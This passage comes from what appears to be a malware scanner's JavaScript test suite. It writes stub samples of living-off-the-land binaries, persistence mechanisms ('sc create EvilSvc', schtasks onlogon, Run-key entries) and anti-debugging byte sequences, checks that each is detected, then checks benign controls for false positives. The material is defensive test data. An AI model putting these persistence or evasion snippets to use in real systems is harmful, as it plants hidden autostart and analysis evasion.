    assert.strictEqual((await scanFileOnDisk(msbPath, sigDb, { skipAuditLog: true })).status, 'infected', 'lolbin_msbuild.xml (CodeTaskFactory) must be detected');

    const msbWritePath = path.join(TMP_DIR, 'lolbin_msbuild_writelines.xml');
    fs.writeFileSync(
      msbWritePath,
      `<Project xmlns="http://schemas.microsoft.com/developer/msbuild/2003">\n  <Target Name="AVTest">\n    <WriteLinesToFile File="AVTEST_MARKER.TXT" Lines="${avMarker}" Overwrite="true"/>\n  </Target>\n</Project>\n`,
      'utf8'
    );
    const rMsbWrite = await scanFileOnDisk(msbWritePath, sigDb, { skipAuditLog: true });
    assert.strictEqual(rMsbWrite.status, 'infected', 'lolbin_msbuild.xml (WriteLinesToFile + namespace) must be detected!');
    assert.ok(rMsbWrite.findings.some((f) => f.id === 'LOTL-MSBUILD-WRITELINES'));
    assert.ok(rMsbWrite.findings.some((f) => f.id === 'SIG-AVTEST-001-MSBUILD'));

    const sctLotlPath = path.join(TMP_DIR, 'lolbin_regsvr32.sct');
    fs.writeFileSync(sctLotlPath, '<scriptlet><script language="JScript">var s = new ActiveXObject("WScript.Shell");</script></scriptlet>', 'utf8');
    assert.strictEqual((await scanFileOnDisk(sctLotlPath, sigDb, { skipAuditLog: true })).status, 'infected', 'lolbin_regsvr32.sct must be detected');

    const htaLotlPath = path.join(TMP_DIR, 'lolbin_rundll32.hta');
    fs.writeFileSync(htaLotlPath, '<script>rundll32 javascript:"\\..\\mshtml,RunHTMLApplication "</script>', 'utf8');
    assert.strictEqual((await scanFileOnDisk(htaLotlPath, sigDb, { skipAuditLog: true })).status, 'infected', 'lolbin_rundll32.hta must be detected');

    // 29d: Persistence (persist_reg_run.reg, persist_service.bat, persist_task.bat, persist_startup.url — suspicious targets)
    const regRunPath = path.join(TMP_DIR, 'persist_reg_run.reg');
    fs.writeFileSync(regRunPath, 'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"Updater"="C:\\Users\\Public\\Temp\\updater.exe"\r\n', 'utf8');
    assert.strictEqual((await scanFileOnDisk(regRunPath, sigDb, { skipAuditLog: true })).status, 'infected', 'persist_reg_run.reg must be detected');

    const svcBatPath = path.join(TMP_DIR, 'persist_service.bat');
    fs.writeFileSync(svcBatPath, '@echo off\nsc create EvilSvc binPath= "C:\\Temp\\svc.exe" start= auto\n', 'utf8');
    assert.strictEqual((await scanFileOnDisk(svcBatPath, sigDb, { skipAuditLog: true })).status, 'infected', 'persist_service.bat must be detected');

    const taskBatPath = path.join(TMP_DIR, 'persist_task.bat');
    fs.writeFileSync(taskBatPath, '@echo off\nschtasks /create /tn "SysCheck" /tr "C:\\Temp\\p.exe" /sc onlogon\n', 'utf8');
    assert.strictEqual((await scanFileOnDisk(taskBatPath, sigDb, { skipAuditLog: true })).status, 'infected', 'persist_task.bat must be detected');

    const urlStartPath = path.join(TMP_DIR, 'persist_startup.url');
    fs.writeFileSync(urlStartPath, '[InternetShortcut]\r\nURL=file:///C:/Users/Public/Temp/payload.exe\r\n', 'utf8');
    assert.strictEqual((await scanFileOnDisk(urlStartPath, sigDb, { skipAuditLog: true })).status, 'infected', 'persist_startup.url must be detected');

    // 29e: Anti-Analysis (>= 3 distinct signals: Debugger + PEB + Timing; Timing + CPUID + VM strings)
    const dbgPath = path.join(TMP_DIR, 'antianalysis_debugger.exe');
    fs.writeFileSync(dbgPath, buildTestPE({
      imports: ['IsDebuggerPresent', 'CheckRemoteDebuggerPresent', 'ExitProcess'],
      textBytes: Buffer.from([
        0x64, 0xa1, 0x30, 0x00, 0x00, 0x00, 0x0f, 0xb6, 0x40, 0x02, // PEB BeingDebugged
        0x0f, 0x31, 0x90, 0x90, 0x0f, 0x31,                         // RDTSC timing pair
        0xc3,
      ]),
    }));
    assert.strictEqual((await scanFileOnDisk(dbgPath, sigDb, { skipAuditLog: true })).status, 'infected', 'antianalysis_debugger.exe (3 signals) must be detected');

    const timPath = path.join(TMP_DIR, 'antianalysis_timing.exe');
    fs.writeFileSync(timPath, buildTestPE({
      imports: ['ExitProcess'],
      textBytes: Buffer.concat([
        Buffer.from([0x0f, 0x31, 0x90, 0x90, 0x0f, 0x31, 0xb8, 0x00, 0x00, 0x00, 0x40, 0x0f, 0xa2, 0xc3]),
        Buffer.from('VMware\0VirtualBox\0', 'ascii'),
      ]),
    }));
    assert.strictEqual((await scanFileOnDisk(timPath, sigDb, { skipAuditLog: true })).status, 'infected', 'antianalysis_timing.exe (3 signals) must be detected');

    console.log(`[PASS] 29. All 17 formats4.md techniques verified (Packers, Emulated Encoders, LOLBins, Persistence, Anti-Analysis = 100%)`);

    // 30. formats4_clean Paired False-Positive Regression Suite (EVERY clean control MUST score 0 / CLEAN!)
    const cleanControls = [];
    const addClean = (name, bufOrStr) => {
      const p = path.join(TMP_DIR, name);
      fs.writeFileSync(p, bufOrStr);
      cleanControls.push({ name, path: p });
    };

    // 30a: Clean PEs with packer section names or high-entropy resource data (NO unpacker stub)
    const cleanUpxName = buildTestPE({ imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'], dataName: 'UPX1', dataBytes: Buffer.from('normal app data\0', 'ascii') });
    cleanUpxName.write('UPX0\0\0\0\0', 0x188, 'ascii');
    addClean('clean_upx_section_name.exe', cleanUpxName);

    addClean('clean_high_entropy_data.exe', buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess', 'HeapAlloc', 'HeapFree', 'GetCommandLineA', 'GetModuleFileNameA', 'CloseHandle', 'CreateFileA', 'ReadFile'],
      dataBytes: crypto.randomBytes(512),
    }));

    // 30b: Clean PEs with bare XOR+ADD loop, bare FNSTENV, or alphanumeric constant (NO malicious payload!)
    addClean('clean_xor_add_loop.exe', buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: Buffer.from([0x80, 0x36, 0x5a, 0x80, 0x06, 0x13, 0x46, 0xe2, 0xf7, 0xc3]),
    }));
    addClean('clean_bare_fnstenv.exe', buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: Buffer.from([0xd9, 0x74, 0x24, 0xfc, 0x5b, 0xc3]),
    }));
    addClean('clean_alnum_string.exe', buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: Buffer.from('AbCdEfGhIjKlMnOpQrStUvWxYz0123456789AbCdEfGhIjKlMnOpQrStUvWxYz0123456789', 'ascii'),
    }));

    // 30c: Clean LOLBin-extension files (benign PS1 -enc + -WindowStyle Hidden, benign WMI, benign MSBuild, benign SCT, benign XML)
    const benignPsB64 = Buffer.from('Write-Host "Build completed successfully"', 'utf16le').toString('base64');
    addClean('clean_ps1_enc.ps1', `powershell.exe -WindowStyle Hidden -EncodedCommand ${benignPsB64}\n`);
    addClean('clean_wmi_monitor.bat', '@echo off\nwmic /namespace:\\\\root\\subscription PATH __EventFilter CREATE Name="F1"\nwmic /namespace:\\\\root\\subscription PATH CommandLineEventConsumer CREATE Name="C1" CommandLineTemplate="C:\\Program Files\\MyMonitor\\alert.exe"\n');
    addClean('clean_msbuild_log.xml', '<Project xmlns="http://schemas.microsoft.com/developer/msbuild/2003">\n  <Target Name="Build">\n    <WriteLinesToFile File="build.log" Lines="Build OK" Overwrite="true"/>\n    <Exec Command="dotnet build"/>\n  </Target>\n</Project>\n');
    addClean('clean_component.sct', '<scriptlet><registration progid="MyApp.Helper"/><script language="JScript">function hello() { return "ok"; }</script></scriptlet>');
    addClean('clean_config.xml', '<?xml version="1.0"?><config><theme>dark</theme><lang>pt-BR</lang></config>');

    // 30d: Clean Persistence files pointing to trusted Program Files / https URLs
    addClean('clean_reg_run.reg', 'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"MyApp"="C:\\Program Files\\MyApp\\updater.exe"\r\n');
    addClean('clean_service.bat', '@echo off\nsc create MyLegitSvc binPath= "C:\\Program Files\\MyApp\\svc.exe" start= auto\n');
    addClean('clean_task.bat', '@echo off\nschtasks /create /tn "MyBackup" /tr "C:\\Program Files\\MyApp\\backup.exe" /sc daily\n');
    addClean('clean_shortcut.url', '[InternetShortcut]\r\nURL=https://docs.example.com/guide\r\n');

    // 30e: Clean PEs with ISOLATED CPUID, isolated RDTSC, or isolated IsDebuggerPresent
    addClean('clean_cpuid_only.exe', buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: Buffer.from([0xb8, 0x00, 0x00, 0x00, 0x40, 0x0f, 0xa2, 0xc3]),
    }));
    addClean('clean_rdtsc_only.exe', buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: Buffer.from([0x0f, 0x31, 0x90, 0x90, 0x0f, 0x31, 0xc3]),
    }));
    addClean('clean_isdbg_only.exe', buildTestPE({
      imports: ['IsDebuggerPresent', 'CheckRemoteDebuggerPresent', 'GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: Buffer.from([0x48, 0x83, 0xec, 0x28, 0x48, 0x83, 0xc4, 0x28, 0xc3]),
    }));
    addClean('clean_peb_beingdebugged_only.exe', buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: Buffer.from([0x64, 0xa1, 0x30, 0x00, 0x00, 0x00, 0x0f, 0xb6, 0x40, 0x02, 0xc3]),
    }));

    for (const c of cleanControls) {
      const r = await scanFileOnDisk(c.path, sigDb, { skipAuditLog: true });
      assert.strictEqual(r.status, 'clean', `FALSE POSITIVE on ${c.name}! Score=${r.score}, Findings=${JSON.stringify(r.findings.map((f) => f.id))}`);
    }
    console.log(`[PASS] 30. formats4_clean Paired False-Positive Regression Suite: ${cleanControls.length}/${cleanControls.length} CLEAN (0 FPs!)`);

    console.log('\nALL 30 OP DETECTION, X86 EMULATION, BEHAVIORAL N-GRAMS, FORMATS 1-4 & ZERO-FP TESTS PASSED!');
  } finally {
    fs.rmSync(TMP_DIR, { recursive: true, force: true });
  }
}

run().catch((err) => {
  console.error('\nTEST FAILED:', err);
  process.exit(1);
});
